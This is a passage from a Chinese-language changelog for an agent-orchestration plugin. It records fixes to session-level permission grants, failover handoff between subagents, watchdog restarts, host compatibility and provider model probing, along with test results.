  代码语义未改；改为使用生产 expand，并补齐「未写工具名授权 / 未写类别规则 /
  命中时不得新增授权球 / deny 不得写规则」四组断言。
- L3 用例原用 `harness({_console})` 收集日志，但 harness 会把切片里的 `console`
  换成内置收集器、`_console` 根本不被注入 → 日志断言恒空。改为读 `h.logs`，
  并加断言「日志必须说『本次未写入任何授权』」。
- 跨产品用例原先 `h` 用 harness 默认表、`h2` 用另一张空表，**即便 product 前缀失效
  也照样通过（假绿）**。改为两表合一，并加一条「同产品另一 ACP 会话也必须免弹」的
  反证控制断言。
- **终审小修配套新增 4 + 5 条用例（全部为纯新增，未改任何既有断言）**：
  - `test/permission-handler-wiring.test.js`
    · `M-2: 同一 toolCall 连发两条、两次 allow-session 均不得失真`——复现 qoder 连发：
      两次点击后「授权球：会话期工具名授权」日志必须各 1 条、含「未能解析出工具名」的
      日志必须为 0 条、首条文案不得出现「此前已存在」（守住首次语义）、次条必须出现、
      两个 `resolved` 的 `outcome` 都必须是 `granted-session`、`toolGrantSize` 仍为 1；
      · `M-2: allow-always 重复点击不得把"此前已授权"说成"已写入"`；
      · `m-1: name 被占位过滤时，pending 载荷的 toolNameSource 必须是真实来源`（3 组载荷）；
      · `m-2: name 为占位值但 toolName 有真名 → 走 L1 用真名`（含跨路径免弹 + 不二次弹窗）。
  - `test/permission-state.test.js`：`resolveToolName 返回 {value, source}` 3 条
    （含「不放宽占位过滤」与 trim 语义）、`m-6：add() 拒写时的 reason 不得留空` 2 条
    （用生产 `expandPathsWithParents` 传相对路径，断言 `reason === 'no-usable-paths'`；
    并守住执行类 `reason` 不被覆盖）。
- **回归反证（G-1 后改为三组变异，措辞已按实测更正）**：
  - **A：只撤 `title` 侧白名单门**（去掉 `TOOL_NAME_SLUGS.has(titleSlug)`）→
    `268 tests / 267 pass / **1 fail** / 0 cancelled，退出码 1`，唯一转红的是
    `permission-pending toolName 取值优先级（仅 TOOL_NAME_SLUGS 收录的 title 可授权）`。
    **这条读数本身就是 G-1 生效的证据**：`external_directory`/`doom_loop` 现在被
    拒绝集拦着，单撤白名单已不能复现 0.7.7。故 A **不再足以**充当 0.7.7 反证——
    本版早前的自报（"撤白名单即 7 条转红"）是在 G-1 之前测的，现已随之失效，此处更正。
  - **B：白名单门 + 拒绝集同时撤（真·0.7.7 等价）**→
    `268 / 256 pass / **12 fail** / 0 cancelled，退出码 1`。12 条含 A 之前那 7 条全部
    （`L1: external_directory`、`L1: doom_loop`、`L2`、`L3`、`L1 regression`、
    `permission-pending toolName 取值优先级`、`m-1：source 报告真正命中的分支`）
    \+ 本 describe 的 `G-1` 端到端条 \+ G-1 单测 describe 的 4 条。
    关键证据仍是 `L1 regression`：`工具名授权为空` 报 `1 !== 0`（expected 0 / actual 1）。
  - **C：只清空 `PERMISSION_SCOPE_SLUGS`（白名单门保留）**→
    `268 / 263 pass / **5 fail** / 0 cancelled，退出码 1`，转红恰为 G-1 的
    `拒绝：external_directory 出现在任一来源`、`拒绝：doom_loop 同样三来源通拒`、
    `拒绝匹配跨写法`、`拒绝集是"只收紧不放宽"` 四条单测 \+ `G-1: …端到端复现终审载荷`
    一条；四条**放行锚点**与全量白名单不误伤用例保持绿（说明它们不依赖拒绝集，
    拒绝集没被拿来当"让测试变绿"的拐杖）。
  - 三轮变异恢复后均回到 `268 / 268 pass / 0 fail / 0 cancelled，退出码 0`，
    `lib/permission-state.js` 每次复原经 `cmp` + md5 双重校验逐字节一致
    （G-1 后基线 `52ae2c75cf0b86b64eb48f85f7c2d65c`）。
- **G-1 新增 7 条用例（全部纯新增，未改任何既有断言）**：
  `test/permission-state.test.js` 的 `describe('v0.7.8 G-1：PERMISSION_SCOPE_SLUGS 三来源拒绝')`
  6 条（三来源拒绝 × 2、跨写法归一化、放行锚点 4 例、15 个白名单成员三侧不误伤、
  被拒后仍回退真名），`test/permission-handler-wiring.test.js:1081` 端到端 1 条
  （复现终审载荷 → `pending.toolName === null`、`toolGrantSize === 0`、
  `toolGrantCovers('external_directory') === false`、落 L3 且日志说「本次未写入任何授权」、
  `outcome === 'allowed-once'`、**第二次同类请求仍弹球**、deny 后仍无授权、
  对照 `{toolName:'bash'}` 仍可解析）。
- **N-1（纯注释）**：`lib/permission-state.js` 的 `resolveToolName` 文档块内曾夹一个
  未闭合的 `/**`（注释不嵌套），导致 `const TOOL_NAME_SOURCE` 的文档注释被吸进上一块。
  已把该块正常闭合（`:474` 的 `*/`），**只动注释**，语法/行为/lint 均无影响。
- 全量：`node --test` → **268 tests / 268 pass / 0 fail / 0 cancelled / 0 skipped / 0 todo**，
  退出码 0（34 suites）；`node scripts/lint.js` → `lint ok: 49 files`，退出码 0。

## [0.7.7] — 2026-10-05

### Fixed

- **B-#1: `allow-always` 落盘失败日志按真实写入结果分支**：此前日志只看 `toolName` 真假
  而不看 `addToolGrant` 返回值，导致占位 toolName（`other` 等）或 `bindParentSessionId`
  为 null 时日志声称「已写入」而实际未写入（与 allow-session 路径不对称）。
  现改为 `const toolGranted = sessionRules.addToolGrant(...)`，日志按 `toolGranted` 分支，
  与 allow-session 路径一致。验收：落盘失败 + 占位 toolName → 无「已写入」；
  落盘失败 + null parentSessionId → 无「已写入」且与 warn 不矛盾；
  落盘失败 + 有效 toolName + 有 parentSessionId → 「已写入」。

### Changed

- **Major-1: `size()` 语义窄化并明确**：`size()` 只统计路径/类别规则条数（注释已更正），
  新增 `toolGrantSize()` 查询工具名授权条数。选择窄化而非合并的理由：现有测试
  `rules.size('parent-1') === 0` 守的是「执行类路径/类别规则不得记忆」不变式，
  合并计数会掩盖该不变式违反。
- **Major-2: M4 仓库内测试覆盖补齐**：`PH_PARAMS` 补入 `missingParentSessionIdWarned`
  （此前缺项会导致测试缺失 parentSessionId 分支时 ReferenceError 崩掉）；新增 5 条
  真实用例覆盖 M4 行为（null parentSessionId 不写入、warn 去重、不影响其它工具、
  B-#1 验收三个场景）。
- **Minor: `missingParentSessionIdWarned` 清理**：在 `subagent/end` 回调中
  `delete(info.id)`（与 `clearRoundRejected` 同步），回合结束后新一轮可重新 warn。
- **Minor: CHANGELOG (a)(d) 断号修复**：v0.7.6 的 M2 披露中 (b)(c) 原为 B1/B2 修复
  自动闭环（占位过滤与 product 作用域已分别处理），现补为：
  - (b) 占位 toolName（`other` 等）在写入与命中两侧均被过滤，不再产生通配授权（B1 修复）；
  - (c) 工具名授权键纳入 product 前缀，不再跨产品越权放行（B2 修复）。
- **Minor: v0.7.5 历史段签名说明**：v0.7.6 中 `addToolGrant`/`toolGrantCovers` 签名
  由 2 参变为 3 参（新增 `product`），v0.7.5 历史段保留原 2 参描述不变。

## [0.7.6] — 2026-10-05

### Fixed

- **B1: 占位 toolName 不再产生通配授权**：`UNINFORMATIVE_CATEGORY`（`other`/`unknown`/`default`/`misc`/空串）
  的 toolName 在写入（`addToolGrant`）与命中（`toolGrantCovers`）两侧均被过滤，返回 false。
  此前，授权 `title:'other'` 后同一主会话内任何产品的 `other` 请求都被静默放行。
- **B2: 工具名授权键增加 product 作用域**：签名改为 `addToolGrant(parentSessionId, product, toolName)` /
  `toolGrantCovers(parentSessionId, product, toolName)`，内部键 = `${productSlug}:${toolName}`。
  此前键仅 `(parentSessionId, toolName)`，导致 qoder 授权 Bash 后 opencode 的 Bash 也被静默放行。

### Changed

- **M1: `allow-always` 落盘失败时的日志不再误导**：当 `cwd`/`paths` 缺失导致持久化落盘失败时，
  日志按 `addToolGrant` 真实返回值分支——写入成功则说「会话级工具名授权已写入」，
  写入失败（占位 toolName 或缺 parentSessionId）则不声称「已写入」。
  不再暗示「不会记忆」（实际会话级可能已记忆）。
- **M2: 补充披露**：
  - (a) opencode 系产品的 `title` 字段实为权限类别（如 `external_directory` = 工作区外读+写），
    故该产品的"工具名授权"实为类别粒度授权，而非单个工具。
  - (b) 占位 toolName（`other`/`unknown`/`default`/`misc` 等）在写入与命中两侧均被过滤，
    不再产生通配授权（B1 修复）。
  - (c) 工具名授权键纳入 product 前缀（`${productSlug}:${toolName}`），不再跨产品越权放行（B2 修复）。
  - (d) v0.6.2(m5)「执行类一律不记忆」的语义在本版被**反转**：执行类工具（`kind:'other'`）
    的路径/类别虽仍不记忆，但其工具名现在可被会话级授权记忆并跨路径免弹。
- **M3: `dispose()` 返回值纳入工具名授权计数**：此前只计路径/类别规则条数，
  工具名授权被清理但不计数 → 只放工具授权的会话销毁时无任何日志。现已修复。
- **M4: `bindParentSessionId` 缺失时加去重 warn 日志**：此前工具名授权在缺少
  主代理会话 id 时既不写入也不命中，且无任何日志，用户表现为「点了『本会话
  总是允许』却每次都还弹」，排障零线索。现加按 `childId` 去重的 warn 日志
  （同会话只打一次），说明「缺少主代理会话 id，本次工具名授权未写入会话级记忆」。
  日志位置：`lib/index.js:386`（allow-session）、`:405`（allow-always）。

## [0.7.5] — 2026-10-05

### Changed

- **会话级授权粒度从路径放宽为工具名**：用户在授权球点「本会话总是允许」后，
  同一主代理会话内、**不同路径**的同名工具调用直接放行，不再重复弹窗。
  记忆寿命 = 主代理会话存续期间（会话销毁即失效），不做进程级全局。
  - 新增 `addToolGrant(parentSessionId, toolName)` / `toolGrantCovers(parentSessionId, toolName)` 方法，
    与既有路径/类别规则并存、互不干扰。
  - 预检通道新增工具名判定：若本次请求的工具名命中该 `parentSessionId` 的工具名授权集合 → 直接放行，
    不进 `Promise.race`（与既有 `sessionRules.cover` 预检同级、同样返回形状）。
  - `permission-pending` 事件新增 `toolName` 字段（取值优先级：`toolCall.name` → `toolCall.toolName` → `toolCall.title`），
    老消费方不受影响（只增不改）。
  - `allow-always` 行为不变（进程级持久化仍按路径键）；额外写入会话级工具名授权作为会话期 bonus。
  - `toolName` 缺失时退化为现有行为（照常弹授权球），绝不因缺字段而误放行。
  - 工具名归一化：`trim()` + `toLowerCase()`；空值/undefined 不写入不命中。

## [0.7.4] — 2026-10-03

配合 dsh-agent-dispatch **1.11.24**：fallback 换档从「自动孙代」改为「主代理显式换档（同级子代理）」。
本仓只负责**阻塞等裁决并如实转达**；换档的决定权与替补的创建都在编排层。

### Added
- **`failoverMode`（`auto` | `notify` | `notify-then-auto`，默认 `notify-then-auto`）与
  `notifyWaitMs`（默认 `90000`）配置**，并随 `product-subagents/submit-failed` 事件下发，
  编排层据此决定「谁来换档」。三种模式**一律使用同级替补**（主代理的直接子级），
  差别只在「谁来决定、何时决定」：
  · `notify-then-auto`：先给主代理机会（`agent_failover`），超时由编排层自动换档；
  · `notify`：纯手动，超时按失败收尾；
  · `auto`：不等待，立即换档（保持 0.7.3 的全自动手感）。
- **`FAILOVER_HANDED_OFF` 错误码**（已归入 `interrupted` 级，绝不判 `failover`）：编排层完成
  交接后 `product_submit` 的收尾错误。
- **有界等待的安全网**：编排层自己的 `notifyWaitMs` 计时器是权威；本插件另加
  `notifyWaitMs + 2s` 的兜底（`finally` 里 `clearTimeout`，正常路径绝不拖住宿主进程），
  保证**编排层存在却不兑现**时本工具调用不会无限期阻塞。

### Changed
- **换档裁决的返回契约统一**：`{ handedOff }`（已交接）/ `{ timedOut, summary, message }`
  （通知模式超时，按失败收尾且信息自解释）/ `{ text }` / `{ exhausted }`（0.7.3 旧编排层，
  继续兼容）/ `null`（不接管）。
- `product_submit` 的模块头注释改写为新模型，并显式记录「交接路径**不得**二次 emit
  `submit-failed`」这条硬约束。

### Fixed
- **`FAILOVER_HANDED_OFF` 绝不可被当成产品故障**。该码未分级时兜底就是 `failover`
  （`classifySubmitFailure` 的最后一行），于是交接完成后再跑一条链 ⇒ **同一任务出现两个替补
  子代理**。现已在 `INTERRUPT_CODES` 中显式列出，与 dsh-agent-dispatch 的 `INTERRUPT_CODES`
  保持同构。

### Tests
- `test/submit-failover-handoff.test.js`（新，12 个用例）：`handedOff` 只 emit 一次
  `submit-failed`、`timedOut` 的自解释文案、载荷里的 `failoverMode` / `notifyWaitMs`
  （含非法值归一）、旧编排层 `{text}` / `{exhausted}` 兼容、`fatal` 完全不调处理器、
  安全网在宽限窗口内收尾。
- `test/submit-failover.test.js`：0.7.3 的既有 12 个用例全部继续通过（向后兼容回归）。

## [0.7.3] — 2026-10-03

### Fixed
- **fallback 链未走完就向父代理释放失败信号（用户现场两次事故的根因之一，配合 dsh-agent-dispatch 1.11.22）**：
  产品会话返回**空正文**（`stopReason=completed` 但无任何文本输出）时，宿主
  `@deepseek-ai/dsh-subagent` 的 `notifySettlement()` 会无条件给父代理发一条
  `Background subagent <childId> finished and will do no further work unless you send it more.`，
  而 Activation 结算发生在 relay child 回合结束的**瞬间**，早于编排层据 `subagent/end`
  做的换档判断。父代理于是先读到「任务已终结」，再看到后台新起一个 child 用同一份任务
  文本重投，误判失败后手工重派 → 两个同角色子代理并发覆盖同一批文件。
  **修法**：失败不再立刻抛给 relay child。`product-submissions` 事件载荷新增
  `onFailover(handler)` 登记口（向后兼容：旧字段一个没删），`product_submit` 在失败时
  **阻塞等待编排层登记的换档处理器**：换档成功 → 把新档答案当本次答案返回并补发
  `submit-ok`（本次提交从未失败）；链走完仍失败 → 抛 `FAILOVER_EXHAUSTED` 且错误文本
  自解释（已尝试哪些 route、各自最后错误）。未登记处理器（对接旧版编排层）时行为与
  0.3.7 逐字等价。
- **失败一律当作「可换档」处理**：`onChildEnd` 侧此前把**任何**产品故障都推进 fallback 链，
  认证失败、参数非法、语法错误这类「重试也不会有改善」的错误也会被换档重跑一遍
  （白烧请求，还把原因掩盖成「换档已停止」）。新增 `lib/submit-failure.js` 做三档分级：
  `failover`（限额/限流/空正文/超时/传输中断/5xx → 静默换下一档）、`fatal`
  （认证/参数/语法/模型不存在/人为拒绝/链已耗尽 → 不换档）、`interrupted`（人为取消）。
  判定顺序：配置覆盖 → 精确错误码 → 文本正则（先 failover 后 fatal）→ **兜底 failover**，
  即只有被明确归入 `fatal` 的才停止换档。等级随事件下发给编排层（权威来源）。

### Added
- `config.submitFailureGrades`：`{ "<错误码>": "failover"|"fatal"|"interrupted" }`，
  覆盖内置分级（大小写不敏感）。两侧（product-subagents / dsh-agent-dispatch）同名同义。
- `lib/submit-failure.js`：`classifySubmitFailure(code, message, overrides)`，纯函数、无依赖。
- `test/submit-failover.test.js`（12 例）：分级的真值表（含 `insufficient_quota` /
  `余额不足` / `overloaded` / 401 / 403 / schema / 模型不存在 / 余额不足 等边界）+
  换档握手的 5 条行为断言（无处理器抛裸错 / 空正文成功返回新档答案 / 429 成功返回 /
  链耗尽抛自解释汇总 / fatal 不调处理器且原样透出原始错误码 / 处理器抛错回落到原错误）。

### Compatibility
- 向后兼容：未登记 `onFailover` 的监听方（旧版 dsh-agent-dispatch）行为**逐字不变**——
  照原样抛错，`submit-failed` 载荷只**新增** `grade` 与 `onFailover` 两个字段。
- `product-subagents` 需要 `dsh-agent-dispatch >= 1.11.22` 才能真正抑制中间态通知；
  反向搭配（本插件新 + 编排层旧）自动退回旧语义，不会出错。

## [0.7.2] — 2026-09-29

### Changed
- **`subagent_progress` 不再为 `hasChildren` 多读一次目录**：0.7.1 曾按宿主
  `listDescendants` 的规则补回该字段，但复核旧实现发现——它只是被拷进
  `listStatus` 后**从未输出**（`product_agents` 同样从不输出），是彻头彻尾的死数据。
  改为与旧行为一致（输出 `activity` / `mode` / `label`），省掉每次查询的一次
  `listChildren` 调用。
- 新增 `test/tool-output.test.js`：用桩上下文驱动 4 个工具的**真实 execute**，
  断言返回值「能原样 JSON 往返」（宿主无损 JSON 规则的本地等价），并顺带钉住
  `activity` 推导与「只读一次父目录」的行为。这是 0.7.1 那类缺陷的回归闸门——
  `npm test` 即可拦住，不依赖宿主重启。

## [0.7.1] — 2026-09-29

### Fixed
- **工具返回值含 `undefined` 属性 → 整个工具报错（旧缺陷，升级后实测暴露）**：宿主用
  `isJsonValue` / `snapshotJsonValue` 校验工具返回值必须「无损 JSON」——`undefined`
  值的自有属性会在 JSON 往返中被丢弃，因此被判非法，整次调用失败：
  `tool "<name>" returned invalid output: value is not lossless JSON`（`ToolOutputError`）。
  实测 `0.1.0-rc.6` 与 `0.2.0-rc.1` **两版同样严格**（不是升级回归），只要有一个可选字段为空就中招：
  `product_agents` 的子代理没有 binding 时 `product: undefined`、`product_wait` 在
  ready/timeout 时 `stopReason: undefined`、`subagent_progress` 的 `mode/label/lastTask/…` 等。
  新增 `lib/json-safe.js` 的 `jsonSafe()`：递归丢弃 `undefined` 属性值（数组项里的 `undefined`
  转 `null`，避免下标位移），6 个工具的出参全部经它收口，后续再加可选字段不会再弄坏调用。
  新增 `test/json-safe.test.js`（含「输出必须能原样 JSON 往返」这条宿主规则的本地编码），
  并把该规则的**两半**（宿主拒绝 undefined / 接受 `jsonSafe` 输出）加进 `npm run check:host`。

## [0.7.0] — 2026-09-29

### Breaking
- **适配 dsh 0.2.0-rc.1(宿主接口换代)**。旧声明 `@deepseek-ai/dsh-subagent` /
  `@deepseek-ai/dsh-tools` `^0.1.0-rc.6` 会让宿主在加载期直接拒绝本插件
  (peerDependencies 与**运行时版本**做 semver 判定,`dsh-app-boot`),现改为
  `~0.2.0-rc.1`、`@deepseek-ai/cordis` 对齐到 `^4.0.4`。**本版本不再支持 dsh 0.1.x**
  (需要旧宿主请留在 0.6.x)。

### Fixed
- **会话连续性恢复链路(冷恢复)在 0.2 上静默失效**：0.2 移除了 `Session.events`
  取值器(改为 `Session.snapshotEvents(fromSeq, toSeqExclusive)`)。`recoverRemoteSessionId`
  与 `foldProgress` / `foldTrace` / `foldTokenUsage` 原先直接读 `session.events`，
  在新宿主上会读到 `undefined` → 目标子会话「找不到 PRODUCT_SESSION 标记」→
  空闲回收/重启后无法重连远程产品会话(且进度、轨迹、token 统计全部为空，无异常)。
  新增 `lib/host-compat.js` 的 `sessionEvents()`：优先 `snapshotEvents()`，
  回退旧的 `events` 取值器——0.1.x 与 0.2.x 共用一条代码路径。
- **`product_wait` 在 0.2 上恒超时**：0.2 的 `ctx.subagents.listChildren()` 返回
  `SubagentCatalogEntry`(`{ id, createdAt, mode, label }`)，**不再带 `activity`**。
  旧代码 `me ? me.activity : 'unknown'` 取到 `undefined` → 既不是 `'unknown'` 也不是
  `'inactive'` → 已结算的子代理也被当作 live 分支一直阻塞到 timeout。
  现按宿主 `listDescendants` 的同款规则从会话存储推导驻留性
  (`sessions.get(id) === undefined ? 'inactive' : 'running'`，见 `childActivity()`)。
- **`product_agents` / `subagent_progress` 的 `activity` 静默变空**：
  同样源于 `listChildren` 条目字段裁撤，现按会话驻留性推导。
  （`subagent_progress` 里的 `hasChildren` 是旧实现拷进 `listStatus` 后从未输出的**死数据**，
  一并去掉——顺带省掉每次查询多读一次该 child 目录的开销；`product_agents` 从不输出该字段。）

### Added
- **`SubagentCapabilities.agentOptions: false`**：0.2 的能力位新增成员且为必填。填 `false`
  是诚实声明——外部产品 CLI 无法兑现宿主的 provider/model/reasoningEffort 覆盖(产品模型与
  档位由 role 与产品自身的 configOptions 决定)。这样一次性(one-shot)带 `agentOptions` 的
  委派会**显式失败**(`UNSUPPORTED_CAPABILITY`)而不是被静默忽略;continuable 路径由
  continuation manager 自行组装，不看该标志位。
- **`npm run check:host`(`scripts/check-host-compat.mjs`)**：对**真实安装的** dsh 运行时
  校验宿主契约——直接调用宿主自己的兼容性判定函数(`dsh-app-boot` 的
  `evaluatePluginCompatibility`，也就是当初拒绝加载的那一个)、核对 subagent / session
  接口面，并把插件的 6 个工具定义拿**运行时那份 `defineTool`** 跑一遍(源码复制到临时树、
  `@deepseek-ai/dsh-tools` 指向运行时副本)。以后每次 DSH 升级先跑它，能提前发现同类断裂。
- `test/host-compat.test.js`：覆盖 `snapshotEvents()` 新路径、旧 `events` 回退、异常/非数组
  读取器，以及「0.2 会话依然能恢复 PRODUCT_SESSION 标记」的回归用例。

## [0.6.1] — 2026-09-19

### Fixed
- **安装态与源码不一致（本地打包链路的 pnpm 缓存陷阱）**：`pnpm add file:.../dsh-plugin-product-subagents-0.6.0.tgz`
  在**同名同版本**下会按 `pnpm-lock.yaml` 里记录的 `integrity` 命中 store 缓存，于是"重新打包 + 重装"
  看起来成功、`node_modules` 里却仍是旧内容（实测：安装态 `lib/bridges/acp.js` sha256 与源码不一致，
  而 tgz 内容本身是正确的）。
  本版本**代码与 0.6.0 完全相同**，仅提升版本号以改变 specifier（新文件名 → 必然重新解析），
  使安装态与源码逐字节一致。发版建议：本地 `file:` 依赖重装后，务必用逐文件 sha256 复核，不要只看
  pnpm 的输出。（未采用 `--force`：它依赖具体 pnpm 版本的缓存行为，不如换 specifier 确定。）

## [0.6.0] — 2026-09-18

### Added
- **ACP 可用模型 / effort 动态取得并透出**：ACP v1 没有 `availableModels`/`session/set_model`，
  唯一的可移植来源是会话的 `configOptions`。现在 bridge 会采集、回写并向外透出这份快照。
  - `config_option_update` 通知被采集（原先只处理 `agent_message_chunk`，快照会在会话生命周期内失真）。
  - 新增事件 `product-subagents/config-options`
    （payload `{childId, product, remoteSessionId, configOptions, at}`），在子代理首次绑定、
    每次 `config_option_update`、以及 `product_submit` 冷恢复后透出。
  - **选项元数据透出（显示名 / 落盘值分离）**：`provider-catalog.json` 的每个 provider 条目增量
  补 `modelOptions` / `effortOptions`（`[{value, name?, description?}]`）与可选的
  `modelEffortOptions`。`value` 是能喂给 `session/set_config_option` 的落盘 id（原样保留，
  不改写不丢弃），`name` 是产品自报的显示名（GUI 下拉不再有理由亮裸 id）；
  `description` 缺失即省略键。分组形态 `SessionConfigSelectGroup[]` 展开收集。
  `models` / `efforts` 纯 value 数组**保留不删**（消费方既有读取路径），新字段是增量。
  新导出 `configOptionEntries()`（`configOptionValues` 现在由它派生）。
  缓存对用户配置只读：探测不写 `agents.json`、不"纠正"已存值，空清单只代表"这次没探到"。
  实测回报（真机、逐条对得上 `set_config_option` 生效）：
  `deveco/GLM-5.1` = value、`DevEco Code/GLM-5.1` = name（回灌 `set model=deveco/GLM-5.1` →
  `currentValue=deveco/GLM-5.1`）；qoder `qmodel_38max`/`Qwen3.8-Max (default)`、
  `reasoning_effort` `xhigh`/`Extra High`…；opencode `effort` `low|high|max|default`
  → `Low|High|Max|Default`（152 个 model 全部带 name）。
- 新增事件 `product-subagents/config-option-error`：配置项应用失败时可被上层观测（不再只有 console.warn）。
- **provider 目录探测与缓存**：新增 `lib/provider-catalog.js`，用一条「建完就弃」的 ACP 会话
  拿到某 provider 的取值域，落盘 `~/.dsh/data/dsh-plugin-product-subagents/provider-catalog.json`
  （`{version:1, updatedAt, providers:{<name>:{models,modelOptions,efforts,effortOptions,modelEfforts?,modelEffortOptions?,source,probedAt,error}}}`），
  原子写 tmp+rename、损坏自愈、TTL 默认 24h。该文件是跨插件的数据面（事件不会自动转发到 GUI）。
  - 新增通知事件 `product-subagents/provider-catalog-updated`（`{providers:[name], at}`，每次缓存写完后发）。
  - 新增请求事件 `product-subagents/probe-provider`（payload `{provider?, cwd?, reason}`；
    `provider` 缺省 = 探测全部已注册 ACP provider；失败同样发 updated）。
  - 新增配置：`providerCatalogTtlMs`、`providerProbeOnStart`（默认 true，仅在缓存过期时拉起进程，
    **只约束启动预探**——`probe-provider` 事件一律真探覆盖，否则 GUI「刷新」按钮会被新鲜条目挡掉）、
    `providerProbeTimeoutMs`（默认 30000，单次探测硬上限，超时写 `error` 且不二次重试）。
  - 目录路径**不开放配置**（故意不提供 `providerCatalogDir`）：`provider-catalog.json` 是跨插件契约，
    消费方按固定路径 `$DSH_HOME/data/dsh-plugin-product-subagents/provider-catalog.json` 读取，
    可配置只会让两仓路径分叉；配了该键会显式 warn 一次而不是静默失效。
  - `efforts` 语义收紧：产品按模型分组时取「当前 model 那一组」，不再给跨模型并集。

### Fixed
- **探测超时/失败会泄漏子进程**：`withTimeout(bridge.create())` 只 reject，`finally` 仅在
  `remote` 非空时 dispose，而 `bridge.create` 内部早已 spawn → 僵死 CLI 留在系统里还占着 stdio。
  现在 a) ACP 桥新增 `options.onSpawn(proc)` 观察者（`providers.js` 转发），prober 拿到句柄，
  超时即 SIGKILL；b) `create()` 落定得比放弃晚时补一次 `dispose`；c) acp.js 自身每个
  「已 spawn 但拿不到 remote」的出口（握手失败、`session/new` 被拒、reconnect 双失败）
  统一走 `killOrphan`。三条路径各有断言用例。
- **effort 硬编码 `configId:'effort'`**：改为「id 精确匹配优先（`effort`/`reasoning_effort`/`thought_level`）
  → `category:'thought_level'` 兜底」。实测 qoder 的 effort 是 `id=reasoning_effort` 且 `category=model`，
  仅靠 category 兜底会把模型档位当成 effort 写回去；model 同理（`id=model` → `category=model`，并排除对方 id）。
- **`setSessionConfigOption` 返回值被丢弃 → model→effort 联动陈旧**（唯一根因）。现在响应里的完整
  `configOptions` 一律回写共享快照后再应用 effort；实测 opencode 切 model 后 thought_level 值域
  由 `low|high|max|default` 变为 `low|medium|high|xhigh|max|default`。
- **配置项应用失败不再静默**：每个 `(kind,value)` 只告警一次，消息带上 agent 真实上报的
  `id(category=…, current=…, values=…)` 取值域，并附 `onConfigError` 回调。
- **手填错 model / effort 不再影响使用（回退到产品默认）**：`applySettings` 从「尽力而为、失败只 warn」
  升级为显式回退链——①空串或 `default` 视为「不指定」，不发调用；②值不在该 option 的 `options[].value`
  取值域内 → **不发** `session/set_config_option`（省一次必然失败的往返）；③产品没有该 option（如
  deveco 无 reasoning 档位）→ 不发；④发出去被产品拒绝 → 捕获，**不抛、不中断 `product_submit` 回合**。
  四种情形会话都沿用当前值（= 产品自己的默认档位），任务照常完成。新导出 `domainAccepts()`
  （空域一律放行：没有依据就判非法会把本来能用的配置挡死；分组形态按全组并集判定，避免误挡
  「换 model 后才合法」的档位）。
  `product-subagents/config-option-error` payload 增补 `{optionId, effective, available[], reason}`，
  `reason ∈ 'no-option' | 'not-in-values' | 'rejected'`；`effective` 优先取 set 响应回写后的
  `currentValue`，否则取会话现值。console.warn 仍按 `(kind,value)` 去重，但事件**每回合都发**，
  便于 dispatch 日志逐回合回答「填了 X 为什么没生效」。

### Tests
- `test/watchdog.test.js` 扩展：configOption 动态解析（纯函数，含 `domainAccepts` 预校验）+ 手搓
  ndjson JSON-RPC 假 agent 走线
  （create 捕获快照、真实 configId 回写、联动刷新、通知采集、告警去重），以及回退链三情形
  ——域外值（不发调用、`effective`=会话现值）、域内值被产品拒绝（捕获不抛、回合照常完成）、
  产品无对应 option（降级、不瞎猜 configId），另加「空串/`default` 不发调用也不报错」。共 26 项。
- `test/provider-catalog.test.js`（21 项）：载荷解析（扁平/分组/畸形）、显示名与 description 取舍
  （`value`↔`name` 分离、无名省略键、`models` 与 `modelOptions` 1:1 对齐）、冻结文件形状、
  TTL/失败语义、探测编排（串行、dispose、失败不影响他者、并发去重、`staleNames`、刷新绕过 TTL）、
  进程清理（超时 SIGKILL、迟到会话补 dispose、`session/new` 被拒收孤儿）。全部注入临时目录与假
  bridge/假 spawn，不依赖真实 CLI 或 API key。

## 0.5.6（2026-09-07）
- 重构：isPermissionPending 泛化为 isHumanWaitPending——豁免判定覆盖任何人类决策等待（授权 pendingDecisions + 预留问答 pendingQuestions 注册表，后者当前无写入方、结构就位）；acp.js 兼容旧键名。设计约束（记档）：ACP 会话任何等待人类决策的期间，看门狗不触发 kill/超时、10 分钟空闲回收自动推迟——问答功能落地时只需把问答挂起注册进 pendingQuestions 即自动获得豁免。

## 0.5.5（2026-09-07）
- 权限等待豁免：ACP 权限请求正等待人类决策期间（pendingDecisions 命中），看门狗不触发无输出冻结/空闲超时（虚拟心跳），10 分钟空闲回收自动推迟——静默等待决策是正常状态而非冻结；决策落定后冻结窗口从该刻重算。新增 isPermissionPending 回调（index.js→providers→acp.js）与 scheduleDispose 推迟逻辑，附单测。

## 0.5.4（2026-09-07）
- submit-ok / submit-failed / permission-pending 事件载荷补 remoteSessionId（binding 的远程会话 id），供编排层透出尾号排查 binding 失配归属。

- 修复（独立复跑发现）：① prompt 传输中断（ACP connection closed/ECONNRESET 等）不再逃逸看门狗循环——按 kill→reconnect→无限重试处理（仅 isClosed/abort/SUBMIT_TIMEOUT 终止）；② reconnect 失败路径加 250ms 防空转延迟；③ connect() 增加 options.spawn 测试缝，watchdog 单测纯 mock 不依赖真实 CLI。watchdog 测试 8/8，全量 95/95。
# Changelog

All notable changes to this project are documented in this file.

## [0.5.3] — 2026-09-07

### Added
- **child-closed 事件订阅**（A）：订阅 `product-subagents/child-closed` 事件 → 取消空闲定时器 + 立即 dispose 远程会话（bridge.dispose → closeSession + SIGTERM），agent-dispatch closeChild 不再依赖 idleTimeoutMs 被动回收。
- **中断语义**（B）：ACP bridge submit 监听 `exec.signal` abort → closeSession + SIGKILL 终止 in-flight prompt，保留 binding 允许后续 reconnect 冷恢复；抛出 `SUBMIT_ABORTED` 错误，submit-failed 事件附带 `interrupted: true` 标记。
- **reconnect 守卫**（C）：新增 `closedChildren` Set——已被 child-closed 标记的 childId 不允许恢复重连，抛出 `RECONNECT_BLOCKED` 错误，不再拉起进程。
- **自动冻结恢复看门狗**（F）：
  - in-flight prompt 连续无输出 ≥ `watchdogNoOutputMs`（默认 180000ms=3 分钟，可通过 provider config 配置）→ kill ACP 进程 → reconnect → 继续等待 prompt。
  - **无限重试**：冻结条件持续则 kill→reconnect 无限循环，唯一终止条件为 child 被 agent_close（`WATCHDOG_CLOSED`）或 interrupt（`SUBMIT_ABORTED`）或 prompt 自然返回。
  - **per-round 状态机**：每轮 submit 重新武装看门狗，prompt 返回/close/interrupt 解除；后续 submit 不受此前 interrupt 影响。
  - **与 C 守卫共用状态源**：`isClosed` 回调检查 `closedChildren` + `signal.aborted`，看门狗 kill→reconnect 循环复用同一判定。
  - 合法长生成区分：`lastActivityAt`（onActivity 实际输出）重置冻结窗口，慢网络/慢模型只要有输出继续等待。
